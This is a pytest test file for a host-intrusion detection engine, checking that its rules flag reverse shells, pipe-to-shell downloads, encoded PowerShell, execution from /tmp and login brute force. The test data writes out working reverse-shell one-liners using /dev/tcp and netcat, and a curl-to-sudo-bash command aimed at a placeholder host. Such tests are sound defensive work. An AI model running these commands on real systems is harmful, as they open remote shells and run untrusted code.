import uuid

import pytest

from app.config import ROOT
from app.detection import DetectionEngine, Rule


@pytest.fixture(scope="module")
def engine():
    return DetectionEngine.from_directory(ROOT / "app" / "rules")


def proc(cmd, name="bash", exe="/bin/bash", os_="linux", **extra):
    return {"event_id": str(uuid.uuid4()), "agent_id": "a1", "os": os_, "category": "process",
            "action": "process_start", "data": {"cmdline": cmd, "name": name, "exe": exe, **extra}}


def rule_ids(engine, event, now=None):
    return {d.rule.id for d in engine.evaluate(event, now=now)}


def test_rules_load(engine):
    assert len(engine.rules) >= 15


@pytest.mark.parametrize("cmd", [
    "bash -c 'bash -i >& /dev/tcp/10.0.0.1/4444 0>&1'",
    "nc -e /bin/sh 10.0.0.1 4444",
    "python3 -c 'import pty; pty.spawn(\"/bin/bash\")'",
])
def test_reverse_shell(engine, cmd):
    assert "proc-reverse-shell" in rule_ids(engine, proc(cmd))


def test_download_exec(engine):
    assert "proc-download-exec" in rule_ids(engine, proc("curl -fsSL http://x.y/a.sh | sudo bash", name="curl"))


def test_benign_command_is_quiet(engine):
    assert rule_ids(engine, proc("ls -la /home", name="ls", exe="/bin/ls")) == set()


def test_windows_rule_ignored_on_linux(engine):
    cmd = "powershell.exe -nop -w hidden -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBi"
    assert "proc-powershell-encoded" not in rule_ids(engine, proc(cmd, os_="linux"))
    assert "proc-powershell-encoded" in rule_ids(engine, proc(cmd, name="powershell.exe", os_="windows"))


def test_exec_from_temp(engine):
    assert "proc-exec-from-temp" in rule_ids(engine, proc("/tmp/x", name="x", exe="/tmp/.x/x"))


def test_threshold_bruteforce(engine):
    def fail(ip):
        return {"event_id": str(uuid.uuid4()), "agent_id": "a1", "os": "linux", "category": "auth",
                "action": "login_failed", "data": {"ip": ip}}

    hits = [rule_ids(engine, fail("1.2.3.4"), now=1000 + i) for i in range(4)]
    assert all("auth-bruteforce" not in h for h in hits)
    assert "auth-bruteforce" not in rule_ids(engine, fail("9.9.9.9"), now=1005)  # autre source, compteur séparé
    assert "auth-bruteforce" in rule_ids(engine, fail("1.2.3.4"), now=1006)


def test_threshold_window_expires():
    rule = Rule.from_dict({"id": "t", "title": "t", "level": "low", "category": "auth",
                           "threshold": {"count": 2, "window_seconds": 10}})
    eng = DetectionEngine([rule])
    e = lambda: {"event_id": str(uuid.uuid4()), "agent_id": "a", "category": "auth", "action": "x", "data": {}}
    assert not eng.evaluate(e(), now=0)
    assert not eng.evaluate(e(), now=20)  # le premier est sorti de la fenêtre
    assert eng.evaluate(e(), now=25)


def test_invalid_level_rejected():
    with pytest.raises(ValueError):
        Rule.from_dict({"id": "x", "title": "x", "level": "urgent"})
